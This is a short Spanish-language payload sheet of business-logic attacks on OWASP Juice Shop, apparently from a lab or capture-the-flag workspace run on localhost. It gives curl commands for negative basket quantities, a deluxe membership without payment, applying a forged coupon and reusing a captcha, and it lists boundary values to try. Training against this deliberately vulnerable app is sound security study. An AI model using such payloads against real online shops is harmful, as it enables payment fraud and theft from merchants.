# Payloads — business-logic

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/09-deluxe-sin-pago.md`.
> El resto de payloads de esta página no se ha ejecutado.

```bash
BASE=http://localhost:3000; H="Authorization: Bearer $TA"; J='Content-Type: application/json'
```

## Cantidad negativa
```bash
curl -s "$BASE/api/BasketItems" -H "$H" -H "$J" -d "{\"ProductId\":1,\"BasketId\":\"$BA\",\"quantity\":-10}"
```
Reto "Payback Time": total negativo en el checkout.

## Membresía sin pago
```bash
curl -s "$BASE/rest/deluxe-membership" -H "$H" -H "$J" -d '{"paymentMode":"ninguno"}' | jq .status
```

## Cupón forjado
Desde la raíz del workspace:
```bash
C=$(python3 primitives/by-class/crypto/z85-coupon.py 10)
curl -s -X PUT "$BASE/rest/basket/$BA/coupon/$(jq -rn --arg c "$C" '$c|@uri')" -H "$H"
```
**Éxito:** `{"discount":10}`. El reto "Forged Coupon" exige al menos 80.

## Captcha
`GET /rest/captcha` devuelve la **respuesta** en el JSON, y el mismo `captchaId`
sirve varias veces. Con 2 envíos ya queda demostrado.

## Valores límite
`0`, `-1`, `0.5`, `1e3`, `null`, `""`, máximo + 1.
